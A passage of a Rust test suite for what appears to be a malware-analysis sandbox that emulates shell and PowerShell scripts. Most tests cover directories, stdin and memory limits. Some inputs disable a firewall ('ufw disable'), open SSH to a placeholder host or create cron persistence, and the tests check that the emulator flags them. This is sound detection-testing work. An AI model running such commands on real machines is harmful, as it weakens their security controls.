    }));
    assert!(result
        .snapshot
        .artifacts
        .iter()
        .any(|artifact| artifact.name == "crontab"));
}

#[test]
fn linux_base64_and_identity_utilities_return_synchronous_output() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    let result = runbox
        .emulate(RunboxInput::LinuxShellScript(
            "printf 'c2FmZQ==' | base64 -d; whoami; uname -a".into(),
        ))
        .unwrap();

    assert!(result
        .snapshot
        .trace
        .iter()
        .any(|event| { event.kind == EventKind::Output && event.message == "safe" }));
    assert!(result
        .snapshot
        .trace
        .iter()
        .any(|event| { event.kind == EventKind::Output && event.message == "analysis" }));
    assert!(result.snapshot.trace.iter().any(|event| {
        event.kind == EventKind::Output && event.message.contains("analysis-linux")
    }));
}

#[test]
fn linux_inline_interpreter_can_dispatch_nested_shell_behavior() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    let result = runbox
        .emulate(RunboxInput::LinuxShellScript(
            r#"python3 -c 'import os; os.system("echo nested > /tmp/python.txt")'"#.into(),
        ))
        .unwrap();

    assert_eq!(
        result
            .snapshot
            .virtual_files
            .iter()
            .find(|file| file.path == "/tmp/python.txt")
            .and_then(|file| file.text.as_deref()),
        Some("nested\n")
    );
    assert!(result
        .snapshot
        .artifacts
        .iter()
        .any(|artifact| artifact.name == "python3-inline-script"));
}

#[test]
fn linux_package_security_and_remote_access_utilities_are_typed() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    let result = runbox
        .emulate(RunboxInput::LinuxShellScript(
            "apt-get install example; ufw disable; ssh analysis@example.invalid".into(),
        ))
        .unwrap();

    assert!(result.snapshot.trace.iter().any(|event| {
        event
            .data
            .get("package_operation")
            .is_some_and(|value| value == "true")
    }));
    assert!(result.snapshot.trace.iter().any(|event| {
        event
            .data
            .get("security_control")
            .is_some_and(|value| value == "true")
    }));
    assert!(result
        .snapshot
        .network_activity
        .iter()
        .any(|activity| activity.url == "tcp://example.invalid"));
}

#[test]
fn linux_systemd_reload_is_not_persistence_by_itself() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    let result = runbox
        .emulate(RunboxInput::LinuxShellScript(
            "systemctl daemon-reload".into(),
        ))
        .unwrap();

    assert!(!result.snapshot.trace.iter().any(|event| {
        event
            .data
            .get("persistence_kind")
            .is_some_and(|kind| kind == "linux_systemd")
    }));
}

fn child_result(limits: AnalysisLimits, program: &str, args: &[&str]) -> ProcessResult {
    let mut runbox = Runbox::new(limits);
    let command_line = std::iter::once(program)
        .chain(args.iter().copied())
        .collect::<Vec<_>>()
        .join(" ");
    runbox
        .process_request(ProcessIntent {
            program: program.into(),
            args: args.iter().map(|argument| (*argument).to_owned()).collect(),
            command_line,
            origin: "test".into(),
            depth: 1,
            stdin: Vec::new(),
            current_directory: String::new(),
            causes: Vec::new(),
        })
        .unwrap()
        .unwrap()
}

#[test]
fn bash_children_start_in_the_callers_directory() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    runbox
        .host_mut()
        .add_virtual_file("/tmp/work/data", b"from work\n")
        .unwrap();
    runbox
        .host_mut()
        .add_virtual_file("/tmp/work/script.sh", b"cat data\n")
        .unwrap();
    runbox
        .host_mut()
        .set_virtual_file_mode("/tmp/work/script.sh", 0o755)
        .unwrap();
    let request = |program: &str, args: &[&str]| ProcessIntent {
        program: program.into(),
        args: args.iter().map(|arg| (*arg).into()).collect(),
        command_line: format!("{program} {}", args.join(" ")),
        origin: "test".into(),
        depth: 1,
        stdin: Vec::new(),
        current_directory: "/tmp/work".into(),
        causes: Vec::new(),
    };
    for (program, args) in [
        ("bash", &["-c", "cat data"][..]),
        ("bash", &["script.sh"][..]),
        ("script.sh", &[][..]),
    ] {
        let result = runbox
            .process_request(request(program, args))
            .unwrap()
            .unwrap();
        assert_eq!(result.stdout_lines(), ["from work"], "{program} {args:?}");
        assert_eq!(result.exit_code, 0);
    }
}

#[test]
fn cmd_children_start_in_the_callers_directory() {
    let mut runbox = Runbox::default();
    runbox
        .host_mut()
        .add_virtual_file(r"C:\work\data", b"from work\r\n")
        .unwrap();
    runbox
        .host_mut()
        .add_virtual_file(r"C:\work\script.cmd", b"@type data\r\n")
        .unwrap();
    for (program, args) in [
        ("cmd.exe", &["/c", "type data"][..]),
        ("script.cmd", &[][..]),
    ] {
        let intent = ProcessIntent {
            program: program.into(),
            args: args.iter().map(|arg| (*arg).into()).collect(),
            command_line: format!("{program} {}", args.join(" ")),
            origin: "test".into(),
            depth: 1,
            stdin: Vec::new(),
            current_directory: r"C:\work".into(),
            causes: Vec::new(),
        };
        let result = runbox.process_request(intent).unwrap().unwrap();
        assert_eq!(result.stdout_lines(), ["from work"], "{program}");
        assert_eq!(result.exit_code, 0);
    }
}

#[test]
fn powershell_children_start_in_the_callers_directory() {
    let mut runbox = Runbox::default();
    runbox
        .host_mut()
        .add_virtual_file(r"C:\work\data", b"from work\r\n")
        .unwrap();
    runbox
        .host_mut()
        .add_virtual_file(r"C:\work\script.ps1", b"Get-Content data")
        .unwrap();
    for (program, args) in [
        ("powershell.exe", &["-Command", "Get-Content data"][..]),
        ("powershell.exe", &["-File", "script.ps1"][..]),
        ("script.ps1", &[][..]),
    ] {
        let intent = ProcessIntent {
            program: program.into(),
            args: args.iter().map(|arg| (*arg).into()).collect(),
            command_line: format!("{program} {}", args.join(" ")),
            origin: "test".into(),
            depth: 1,
            stdin: Vec::new(),
            current_directory: r"C:\work".into(),
            causes: Vec::new(),
        };
        let result = runbox.process_request(intent).unwrap().unwrap();
        assert_eq!(result.stdout_lines(), ["from work"], "{program} {args:?}");
        assert_eq!(result.exit_code, 0);
    }
}

#[test]
fn powershell_launched_children_inherit_the_current_directory() {
    let mut runbox = Runbox::default();
    runbox
        .host_mut()
        .add_virtual_file(r"C:\work\data", b"from work\r\n")
        .unwrap();
    let result = runbox
        .emulate(RunboxInput::PowerShellScript(
            r"Set-Location C:\work; cmd.exe /c 'type data'".into(),
        ))
        .unwrap();
    assert!(result
        .snapshot
        .trace
        .iter()
        .any(|event| { event.kind == EventKind::Output && event.message == "from work" }));
}

#[test]
fn powershell_launch_errors_fail_without_depending_on_trace() {
    for args in [
        vec!["-File", r"C:\Temp\missing.ps1"],
        vec!["-File"],
        vec!["-EncodedCommand", "not-base64!"],
        vec!["-EncodedCommand"],
        vec!["-Command"],
    ] {
        for (trace_limit, scheduled) in [(0, false), (100, false), (0, true), (100, true)] {
            let mut runbox = Runbox::new(AnalysisLimits {
                max_trace_events: trace_limit,
                ..AnalysisLimits::default()
            });
            let intent = ProcessIntent {
                program: "powershell".into(),
                args: args.iter().map(|arg| (*arg).into()).collect(),
                command_line: "powershell".into(),
                origin: "test".into(),
                depth: 1,
                stdin: Vec::new(),
                current_directory: r"C:\Temp".into(),
                causes: Vec::new(),
            };
            let result = if scheduled {
                runbox.process_intent(intent).unwrap();
                let result = runbox
                    .run_next_process_slice()
                    .unwrap()
                    .unwrap()
                    .result
                    .unwrap();
                assert_eq!(
                    runbox.host().processes()[0].state,
                    emulator_core::ProcessState::Exited(result.exit_code)
                );
                result
            } else {
                runbox.process_request(intent).unwrap().unwrap()
            };
            assert_ne!(
                result.exit_code, 0,
                "{args:?}, trace {trace_limit}, scheduled {scheduled}"
            );
            assert!(
                !result.stderr.is_empty(),
                "{args:?}, trace {trace_limit}, scheduled {scheduled}"
            );
        }
    }
}

#[test]
fn cmd_preserves_child_and_file_stream_bytes() {
    let data = b"a\xff\r\nb\nlast";
    for scheduled in [false, true] {
        for (command, expected) in [
            (
                "powershell -Command Write-Host -NoNewline hello",
                b"hello".as_slice(),
            ),
            (r"type C:\source", data.as_slice()),
            (r"type C:\source | bash -c cat", data.as_slice()),
            (r"type C:\source > C:\destination", b"".as_slice()),
        ] {
            let mut runbox = Runbox::new(AnalysisLimits {
                max_trace_events: 0,
                ..AnalysisLimits::default()
            });
            runbox
                .host_mut()
                .add_virtual_file(r"C:\source", data)
                .unwrap();
            let intent = ProcessIntent {
                program: "cmd.exe".into(),
                args: vec!["/c".into(), command.into()],
                command_line: "cmd stream test".into(),
                origin: "test".into(),
                depth: 0,
                stdin: Vec::new(),
                current_directory: r"C:\".into(),
                causes: Vec::new(),
            };
            let result = if scheduled {
                runbox.process_intent(intent).unwrap();
                runbox
                    .run_next_process_slice()
                    .unwrap()
                    .unwrap()
                    .result
                    .unwrap()
            } else {
                runbox.process_request(intent).unwrap().unwrap()
            };
            assert_eq!(result.exit_code, 0, "{command}");
            assert_eq!(result.stdout, expected, "{command}");
            if command.contains("destination") {
                assert_eq!(
                    runbox.host().virtual_file(r"C:\destination"),
                    Some(data.as_slice())
                );
            }
        }
    }
}

#[test]
fn cmd_preserves_binary_stderr_and_batch_pipe_bytes() {
    let data = b"a\xff\r\nb\nlast";
    for trace_limit in [0, 1] {
        for scheduled in [false, true] {
            for (program, args, expected_stdout, expected_stderr) in [
                (
                    "cmd.exe",
                    vec!["/c", r#"type C:\source | bash -c "cat 1>&2""#],
                    b"".as_slice(),
                    data.as_slice(),
                ),
                (
                    "cmd.exe",
                    vec!["/c", r#"type C:\source | bash -c "cat 1>&2" 2>&1"#],
                    data.as_slice(),
                    b"".as_slice(),
                ),
                (
                    "cmd.exe",
                    vec!["/c", r#"type C:\source | bash -c "cat 1>&2" 2>C:\error"#],
                    b"".as_slice(),
                    b"".as_slice(),
                ),
                (r"C:\test.bat", vec![], data.as_slice(), b"".as_slice()),
            ] {
                let mut runbox = Runbox::new(AnalysisLimits {
                    max_trace_events: trace_limit,
                    ..AnalysisLimits::default()
                });
                runbox
                    .host_mut()
                    .add_virtual_file(r"C:\source", data)
                    .unwrap();
                runbox
                    .host_mut()
                    .add_virtual_file(
                        r"C:\test.bat",
                        b"@echo off\r\ncall :sub | bash -c cat\r\ngoto :eof\r\n:sub\r\ntype C:\\source\r\nexit /b\r\n",
                    )
                    .unwrap();
                let redirected = args.last().is_some_and(|arg| arg.contains(r"2>C:\error"));
                let intent = ProcessIntent {
                    program: program.into(),
                    args: args.into_iter().map(str::to_owned).collect(),
                    command_line: "cmd byte stream test".into(),
                    origin: "test".into(),
                    depth: 0,
                    stdin: Vec::new(),
                    current_directory: r"C:\".into(),
                    causes: Vec::new(),
                };
                let result = if scheduled {
                    runbox.process_intent(intent).unwrap();
                    runbox
                        .run_next_process_slice()
                        .unwrap()
                        .unwrap()
                        .result
                        .unwrap()
                } else {
                    runbox.process_request(intent).unwrap().unwrap()
                };
                assert_eq!(
                    result.stdout, expected_stdout,
                    "{program}, {scheduled}, {trace_limit}"
                );
                assert_eq!(
                    result.stderr, expected_stderr,
                    "{program}, {scheduled}, {trace_limit}"
                );
                assert_eq!(result.exit_code, 0);
                if redirected {
                    assert_eq!(
                        runbox.host().virtual_file(r"C:\error"),
                        Some(data.as_slice())
                    );
                }
            }
        }
    }
}

#[test]
fn cmd_file_read_budget_errors_propagate_through_dispatch() {
    for command in [
        r"type C:\source",
        r"copy C:\source C:\destination",
        r"for /f %i in (C:\source) do echo %i",
    ] {
        for scheduled in [false, true] {
            let mut runbox = Runbox::new(AnalysisLimits {
                max_accounted_memory_bytes: Some(command.len()),
                max_trace_events: 0,
                ..AnalysisLimits::default()
            });
            runbox
                .host_mut()
                .add_virtual_file(r"C:\source", b"data")
                .unwrap();
            let intent = ProcessIntent {
                program: "cmd.exe".into(),
                args: vec!["/c".into(), command.into()],
                command_line: "cmd file read limit test".into(),
                origin: "test".into(),
                depth: 0,
                stdin: Vec::new(),
                current_directory: r"C:\".into(),
                causes: Vec::new(),
            };
            let limited = if scheduled {
                runbox.process_intent(intent).unwrap();
                matches!(
                    runbox.run_next_process_slice(),
                    Err(RunboxError::Host(emulator_core::HostError::MemoryLimit))
                )
            } else {
                matches!(
                    runbox.process_request(intent),
                    Err(emulator_core::HostError::MemoryLimit)
                )
            };
            assert!(limited, "{command}, {scheduled}");
            assert!(runbox.host().virtual_file(r"C:\destination").is_none());
            assert_eq!(runbox.host().memory_budget().unwrap().used(), 0);
        }
    }
}

#[test]
fn cmd_if_exist_uses_metadata_through_dispatch() {
    let command = r"if exist C:\source echo found";
    for scheduled in [false, true] {
        let mut runbox = Runbox::new(AnalysisLimits {
            max_accounted_memory_bytes: Some(command.len()),
            ..AnalysisLimits::default()
        });
        runbox
            .host_mut()
            .add_virtual_file(r"C:\source", b"data")
            .unwrap();
        let intent = ProcessIntent {
            program: "cmd.exe".into(),
            args: vec!["/c".into(), command.into()],
            command_line: "cmd metadata test".into(),
            origin: "test".into(),
            depth: 0,
            stdin: Vec::new(),
            current_directory: r"C:\".into(),
            causes: Vec::new(),
        };
        let result = if scheduled {
            runbox.process_intent(intent).unwrap();
            runbox
                .run_next_process_slice()
                .unwrap()
                .unwrap()
                .result
                .unwrap()
        } else {
            runbox.process_request(intent).unwrap().unwrap()
        };
        assert_eq!(result.stdout, b"found\r\n");
        assert_eq!(runbox.host().snapshot().limits_reached, 0);
    }
}

#[test]
fn cmd_pipeline_buffers_share_command_memory_budget() {
    let command = "echo abcde | rem";
    for scheduled in [false, true] {
        for extra in [6, 7] {
            let mut runbox = Runbox::new(AnalysisLimits {
                max_accounted_memory_bytes: Some(command.len() + extra),
                max_trace_events: 0,
                ..AnalysisLimits::default()
            });
            let intent = ProcessIntent {
                program: "cmd.exe".into(),
                args: vec!["/c".into(), command.into()],
                command_line: "cmd pipeline limit test".into(),
                origin: "test".into(),
                depth: 0,
                stdin: Vec::new(),
                current_directory: r"C:\".into(),
                causes: Vec::new(),
            };
            let result = if scheduled {
                runbox.process_intent(intent).unwrap();
                runbox
                    .run_next_process_slice()
                    .map(|slice| slice.unwrap().result.unwrap())
                    .map_err(|error| {
                        matches!(
                            error,
                            RunboxError::Host(emulator_core::HostError::MemoryLimit)
                        )
                    })
            } else {
                runbox
                    .process_request(intent)
                    .map(|result| result.unwrap())
                    .map_err(|error| matches!(error, emulator_core::HostError::MemoryLimit))
            };
            if extra == 7 {
                assert_eq!(result.unwrap().exit_code, 0);
            } else {
                assert!(matches!(result, Err(true)));
            }
            assert_eq!(runbox.host().memory_budget().unwrap().used(), 0);
        }
    }
}

#[test]
fn host_handle_resize_is_forwarded_through_runbox() {
    let mut runbox = Runbox::new(AnalysisLimits::default());
    runbox.host_mut().add_virtual_file(r"C:\a", b"abc").unwrap();
    let lease = Host::lease_virtual_file_write(
        &mut runbox,
        r"C:\a",
        false,
        false,
        false,
        Engine::Runbox,
        0,
    )
    .unwrap()
    .unwrap();
    assert!(Host::set_virtual_file_write_handle_len(
        &mut runbox,
        lease.handle(),
        5,
        Engine::Runbox,
        0
    )
    .unwrap());
    assert_eq!(
        runbox.host().virtual_file(r"C:\a"),
        Some(b"abc\0\0".as_slice())
    );
    assert!(Host::close_virtual_file_write_handle(
        &mut runbox,
        lease.handle()
    ));
}

#[test]
fn host_read_write_handle_is_forwarded_through_runbox() {
    let mut runbox = Runbox::new(AnalysisLimits::default());
    runbox
        .host_mut()
        .add_virtual_file(r"C:\a", b"abcd")
        .unwrap();
    let lease =
        Host::lease_virtual_file_read_write(&mut runbox, r"C:\a", false, false, Engine::Runbox, 0)
            .unwrap()
            .unwrap();
    assert_eq!(
        Host::virtual_write_handle_size(&runbox, lease.handle()),
        Some(4)
    );
    assert_eq!(
        Host::read_virtual_file_write_handle(&mut runbox, lease.handle(), 2).unwrap(),
        Some(b"ab".to_vec())
    );
    assert!(
        Host::write_virtual_file_handle(&mut runbox, lease.handle(), b"Z", Engine::Runbox, 0)
            .unwrap()
    );
    assert_eq!(
        runbox.host().virtual_file(r"C:\a"),
        Some(b"abZd".as_slice())
    );
}

#[test]
fn powershell_new_object_stream_preserves_bytes_through_dispatch() {
    let command = "$bytes = [byte[]](1, 2, 3); \
                   $stream = New-Object IO.MemoryStream -ArgumentList $bytes; \
                   $stream.WriteByte(9); [Convert]::ToBase64String($stream.ToArray())";
    for scheduled in [false, true] {
        let mut runbox = Runbox::new(AnalysisLimits {
            max_trace_events: 0,
            ..AnalysisLimits::default()
        });
        let intent = ProcessIntent {
            program: "powershell.exe".into(),
            args: vec!["-Command".into(), command.into()],
            command_line: "powershell stream test".into(),
            origin: "test".into(),
            depth: 0,
            stdin: Vec::new(),
            current_directory: r"C:\".into(),
            causes: Vec::new(),
        };
        let result = if scheduled {
            runbox.process_intent(intent).unwrap();
            runbox
                .run_next_process_slice()
                .unwrap()
                .unwrap()
                .result
                .unwrap()
        } else {
            runbox.process_request(intent).unwrap().unwrap()
        };
        assert_eq!(result.stdout, b"CQID\n");
        assert_eq!(result.exit_code, 0);
    }
}

#[test]
fn powershell_file_stream_tracks_moved_files_through_dispatch() {
    let command = r"$s = [IO.FileStream]::new('C:\source'); Move-Item 'C:\source' 'C:\destination'; $s.WriteByte(90); $s.Close()";
    for scheduled in [false, true] {
        let mut runbox = Runbox::new(AnalysisLimits::default());
        runbox
            .host_mut()
            .add_virtual_file(r"C:\source", b"ABC")
            .unwrap();
        let intent = ProcessIntent {
            program: "powershell.exe".into(),
            args: vec!["-Command".into(), command.into()],
            command_line: "powershell file stream move test".into(),
            origin: "test".into(),
            depth: 0,
            stdin: Vec::new(),
            current_directory: r"C:\".into(),
            causes: Vec::new(),
        };
        let result = if scheduled {
            runbox.process_intent(intent).unwrap();
            runbox
                .run_next_process_slice()
                .unwrap()
                .unwrap()
                .result
                .unwrap()
        } else {
            runbox.process_request(intent).unwrap().unwrap()
        };
        assert_eq!(result.exit_code, 0);
        assert_eq!(runbox.host().virtual_file(r"C:\source"), None);
        assert_eq!(
            runbox.host().virtual_file(r"C:\destination"),
            Some(&b"ZBC"[..])
        );
    }
}

#[test]
fn powershell_file_stream_read_limit_propagates_through_dispatch() {
    let command = r"$stream = [IO.FileStream]::new('C:\source')";
    for scheduled in [false, true] {
        let mut runbox = Runbox::new(AnalysisLimits {
            max_accounted_memory_bytes: Some(command.len()),
            max_trace_events: 0,
            ..AnalysisLimits::default()
        });
        runbox
            .host_mut()
            .add_virtual_file(r"C:\source", b"data")
            .unwrap();
        let intent = ProcessIntent {
            program: "powershell.exe".into(),
            args: vec!["-Command".into(), command.into()],
            command_line: "powershell file stream limit test".into(),
            origin: "test".into(),
            depth: 0,
            stdin: Vec::new(),
            current_directory: r"C:\".into(),
            causes: Vec::new(),
        };
        let limited = if scheduled {
            runbox.process_intent(intent).unwrap();
            matches!(
                runbox.run_next_process_slice(),
                Err(RunboxError::Host(emulator_core::HostError::MemoryLimit))
            )
        } else {
            matches!(
                runbox.process_request(intent),
                Err(emulator_core::HostError::MemoryLimit)
            )
        };
        assert!(limited, "{scheduled}");
        assert_eq!(
            runbox.host().virtual_file(r"C:\source"),
            Some(b"data".as_slice())
        );
        assert_eq!(runbox.host().memory_budget().unwrap().used(), 0);
    }
}

#[test]
fn powershell_static_file_read_limit_propagates_through_dispatch() {
    for method in ["ReadAllText", "ReadAllBytes"] {
        let command = format!("[IO.File]::{method}('C:\\source')");
        for scheduled in [false, true] {
            for spare in [3, 4] {
                let mut runbox = Runbox::new(AnalysisLimits {
                    max_accounted_memory_bytes: Some(command.len() + spare),
                    ..AnalysisLimits::default()
                });
                runbox
                    .host_mut()
                    .add_virtual_file(r"C:\source", b"data")
                    .unwrap();
                let intent = ProcessIntent {
                    program: "powershell.exe".into(),
                    args: vec!["-Command".into(), command.clone()],
                    command_line: "powershell static file read test".into(),
                    origin: "test".into(),
                    depth: 0,
                    stdin: Vec::new(),
                    current_directory: r"C:\".into(),
                    causes: Vec::new(),
                };
                let result = if scheduled {
                    runbox.process_intent(intent).unwrap();
                    runbox
                        .run_next_process_slice()
                        .map(|slice| slice.unwrap().result.unwrap())
                        .map_err(|error| {
                            matches!(
                                error,
                                RunboxError::Host(emulator_core::HostError::MemoryLimit)
                            )
                        })
                } else {
                    runbox
                        .process_request(intent)
                        .map(|result| result.unwrap())
                        .map_err(|error| matches!(error, emulator_core::HostError::MemoryLimit))
                };
                if spare == 3 {
                    assert!(result.unwrap_err());
                } else {
                    assert_eq!(result.unwrap().stdout, b"data\n");
                }
                assert_eq!(runbox.host().memory_budget().unwrap().used(), 0);
            }
        }
    }
}

#[test]
fn powershell_child_stdout_preserves_no_newline() {
    let mut runbox = Runbox::new(AnalysisLimits {
        max_trace_events: 0,
        ..AnalysisLimits::default()
    });
    for (script, expected) in [
        ("Write-Host -NoNewline 'a'", b"a".as_slice()),
        (
            "Write-Host 'a' -NoNewline; Write-Host 'b'; Write-Output 'c'",
            b"ab\nc\n".as_slice(),
        ),
        (
            "Write-Host 'a' -NoNewline:$false; Write-Host 'b' -NoNewline:$true",
            b"a\nb".as_slice(),
        ),
        ("Write-Output 'a'; Write-Host 'b'", b"a\nb\n".as_slice()),
    ] {
        for scheduled in [false, true] {
            let intent = ProcessIntent {
                program: "powershell".into(),
                args: vec!["-Command".into(), script.into()],
                command_line: "powershell".into(),
                origin: "test".into(),
                depth: 1,
                stdin: Vec::new(),
                current_directory: r"C:\Temp".into(),
                causes: Vec::new(),
            };
            let result = if scheduled {
                runbox.process_intent(intent).unwrap();
                runbox
                    .run_next_process_slice()
                    .unwrap()
                    .unwrap()
                    .result
                    .unwrap()
            } else {
                runbox.process_request(intent).unwrap().unwrap()
            };
            assert_eq!(result.stdout, expected, "{script}, scheduled {scheduled}");
        }
    }
}

#[test]
fn powershell_pipeline_input_is_distinct_from_inherited_stdin() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    let intent = ProcessIntent {
        program: "pwsh".into(),
        args: vec![
            "-Command".into(),
            r#"Write-Output 'pipe' | pwsh -Command "Write-Output ('child:' + [Console]::ReadLine())"; Write-Output ([Console]::ReadLine())"#.into(),
        ],
        command_line: "powershell pipeline stdin test".into(),
        origin: "test".into(),
        depth: 0,
        stdin: b"outside\n".to_vec(),
        current_directory: "/".into(),
        causes: Vec::new(),
    };
    let result = runbox.process_request(intent).unwrap().unwrap();
    assert_eq!(result.stdout, b"child:pipe\noutside\n");
    assert_eq!(result.stdin_consumed, Some(8));
}

#[test]
fn powershell_native_children_share_inherited_stdin_cursor() {
    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    let intent = ProcessIntent {
        program: "pwsh".into(),
        args: vec![
            "-Command".into(),
            r#"pwsh -Command "Write-Output ([Console]::ReadLine())"; Write-Output ([Console]::ReadLine())"#.into(),
        ],
        command_line: "nested powershell stdin test".into(),
        origin: "test".into(),
        depth: 0,
        stdin: b"first\nsecond\nremaining".to_vec(),
        current_directory: "/".into(),
        causes: Vec::new(),
    };
    let result = runbox.process_request(intent).unwrap().unwrap();
    assert_eq!(result.stdout, b"first\nsecond\n");
    assert_eq!(result.stdin_consumed, Some(13));
}

#[test]
fn powershell_console_readline_consumes_inherited_stdin() {
    for scheduled in [false, true] {
        let mut runbox = Runbox::new_linux(AnalysisLimits::default());
        let intent = ProcessIntent {
            program: "pwsh".into(),
            args: vec![
                "-Command".into(),
                "Write-Output ([Console]::ReadLine()); Write-Output ([Console]::ReadLine())".into(),
            ],
            command_line: "pwsh console stdin test".into(),
            origin: "test".into(),
            depth: 0,
            stdin: b"first\r\nsecond\nremaining".to_vec(),
            current_directory: "/".into(),
            causes: Vec::new(),
        };
        let result = if scheduled {
            runbox.process_intent(intent).unwrap();
            runbox
                .run_next_process_slice()
                .unwrap()
                .unwrap()
                .result
                .unwrap()
        } else {
            runbox.process_request(intent).unwrap().unwrap()
        };
        assert_eq!(result.stdout, b"first\nsecond\n", "scheduled {scheduled}");
        assert_eq!(result.stdin_consumed, Some(14), "scheduled {scheduled}");
    }

    let mut runbox = Runbox::new_linux(AnalysisLimits::default());
    runbox
        .host_mut()
        .add_virtual_file("/reader.ps1", b"Write-Output ([Console]::ReadLine())")
        .unwrap();
    runbox
        .host_mut()
        .set_virtual_file_mode("/reader.ps1", 0o755)
        .unwrap();
    for (program, args) in [
        ("pwsh", vec!["-File", "/reader.ps1"]),
        ("/reader.ps1", vec![]),
    ] {
        let result = runbox
            .process_request(ProcessIntent {
                program: program.into(),
                args: args.iter().map(|arg| (*arg).into()).collect(),
                command_line: program.into(),
                origin: "test".into(),
                depth: 0,
                stdin: b"first\nremaining\n".to_vec(),
                current_directory: "/".into(),
                causes: Vec::new(),
            })
            .unwrap()
            .unwrap();
        assert_eq!(result.stdout, b"first\n", "{program}");
        assert_eq!(result.stdin_consumed, Some(6), "{program}");
    }

    let result = runbox
        .process_request(ProcessIntent {
            program: "bash".into(),
            args: vec![
                "-c".into(),
                "pwsh -c 'Write-Output ([Console]::ReadLine())'; cat".into(),
            ],
            command_line: "bash console stdin test".into(),
            origin: "test".into(),
            depth: 0,
            stdin: b"first\nremaining\n".to_vec(),
            current_directory: "/".into(),
            causes: Vec::new(),
        })
        .unwrap()
        .unwrap();
    assert_eq!(result.stdout, b"first\nremaining\n");
}

#[test]
fn powershell_command_dash_executes_inherited_stdin() {
    for (input, expected, code) in [
        (
            b"Write-Output 'first'\nWrite-Output 'second'\n".as_slice(),
            b"first\nsecond\n".as_slice(),
            0,
        ),
        (b"".as_slice(), b"".as_slice(), 0),
        (b"exit 7\n".as_slice(), b"".as_slice(), 7),
    ] {
        for scheduled in [false, true] {
            let mut runbox = Runbox::new_linux(AnalysisLimits {
                max_trace_events: 0,
                ..AnalysisLimits::default()
            });
            let intent = ProcessIntent {
                program: "pwsh".into(),
                args: vec!["-Command".into(), "-".into()],
                command_line: "pwsh -Command -".into(),
                origin: "test".into(),
                depth: 0,
                stdin: input.to_vec(),
                current_directory: "/".into(),
                causes: Vec::new(),
            };
            let result = if scheduled {
                runbox.process_intent(intent).unwrap();
                runbox
                    .run_next_process_slice()
                    .unwrap()
                    .unwrap()
                    .result
                    .unwrap()
            } else {
                runbox.process_request(intent).unwrap().unwrap()
            };
            assert_eq!(result.stdout, expected, "scheduled {scheduled}");
            assert_eq!(result.exit_code, code, "scheduled {scheduled}");
            assert_eq!(
                result.stdin_consumed,
                Some(input.len()),
                "scheduled {scheduled}"
            );
        }

        let mut runbox = Runbox::new_linux(AnalysisLimits::default());
        let result = runbox
            .process_request(ProcessIntent {
                program: "bash".into(),
                args: vec!["-c".into(), "pwsh -c -; cat".into()],
                command_line: "bash stdin test".into(),
                origin: "test".into(),
                depth: 0,
                stdin: b"Write-Output 'ok'\n".to_vec(),
                current_directory: "/".into(),
                causes: Vec::new(),
            })
            .unwrap()
            .unwrap();
        assert_eq!(result.stdout, b"ok\n");
        assert_eq!(result.stdin_consumed, Some(b"Write-Output 'ok'\n".len()));
    }
}

#[test]
fn powershell_file_dash_executes_inherited_stdin() {
    for (input, expected, code) in [
        (
            b"Write-Output 'first'\nWrite-Output 'second'\n".as_slice(),
            b"first\nsecond\n".as_slice(),
            0,
        ),
        (b"".as_slice(), b"".as_slice(), 0),
        (b"exit 7\n".as_slice(), b"".as_slice(), 7),
    ] {
        for scheduled in [false, true] {
            let mut runbox = Runbox::new_linux(AnalysisLimits {
                max_trace_events: 0,
                ..AnalysisLimits::default()
            });
            let intent = ProcessIntent {
                program: "pwsh".into(),
                args: vec!["-File".into(), "-".into()],
                command_line: "pwsh -File -".into(),
                origin: "test".into(),
                depth: 0,
                stdin: input.to_vec(),
                current_directory: "/".into(),
                causes: Vec::new(),
            };
            let result = if scheduled {
                runbox.process_intent(intent).unwrap();
                runbox
                    .run_next_process_slice()
                    .unwrap()
                    .unwrap()
                    .result
                    .unwrap()
            } else {
                runbox.process_request(intent).unwrap().unwrap()
            };
            assert_eq!(result.stdout, expected, "scheduled {scheduled}");
            assert_eq!(result.exit_code, code, "scheduled {scheduled}");
            assert_eq!(
                result.stdin_consumed,
                Some(input.len()),
                "scheduled {scheduled}"
            );
        }
    }
}

#[test]
fn powershell_script_from_stdin_respects_memory_budget() {
    let input = b"Write-Output 'ok'\n";
    for option in ["-Command", "-File"] {
        for scheduled in [false, true] {
            for limit in [input.len() - 1, input.len()] {
                let mut runbox = Runbox::new_linux(AnalysisLimits {
                    max_accounted_memory_bytes: Some(limit),
                    ..AnalysisLimits::default()
                });
                let intent = ProcessIntent {
                    program: "pwsh".into(),
                    args: vec![option.into(), "-".into()],
                    command_line: "pwsh stdin memory test".into(),
                    origin: "test".into(),
                    depth: 0,
                    stdin: input.to_vec(),
                    current_directory: "/".into(),
                    causes: Vec::new(),
                };
                let result = if scheduled {
                    runbox.process_intent(intent).unwrap();
                    runbox
                        .run_next_process_slice()
                        .map(|slice| slice.unwrap().result.unwrap())
                        .map_err(|error| {
                            matches!(
                                error,
                                RunboxError::Host(emulator_core::HostError::MemoryLimit)
                            )
                        })
                } else {
                    runbox
                        .process_request(intent)
                        .map(|result| result.unwrap())
                        .map_err(|error| matches!(error, emulator_core::HostError::MemoryLimit))
                };
                if limit < input.len() {
                    assert!(matches!(result, Err(true)));
                } else {
                    let result = result.unwrap();
                    assert_eq!(result.stdout, b"ok\n");
                    assert_eq!(result.stdin_consumed, Some(input.len()));
                }
                assert_eq!(runbox.host().memory_budget().unwrap().used(), 0);
            }
        }
        for (limit, succeeds) in [(4, false), (5, true)] {
            let mut runbox = Runbox::new_linux(AnalysisLimits {
                max_accounted_memory_bytes: Some(limit),
                ..AnalysisLimits::default()
            });
            let intent = ProcessIntent {
                program: "pwsh".into(),
                args: vec!["-Command".into(), "-".into()],
                command_line: "pwsh stdin memory test".into(),
                origin: "test".into(),
                depth: 0,
                stdin: b"#\xff\n".to_vec(),
                current_directory: "/".into(),
                causes: Vec::new(),
            };
            let result = runbox.process_request(intent);
            if succeeds {
                assert_eq!(result.unwrap().unwrap().stdin_consumed, Some(3));
            } else {
                assert!(matches!(result, Err(emulator_core::HostError::MemoryLimit)));
            }
            assert_eq!(runbox.host().memory_budget().unwrap().used(), 0);
        }
    }
}

#[test]
fn powershell_encoded_command_respects_shared_memory_budget() {
    let command = "Write-Output ok";
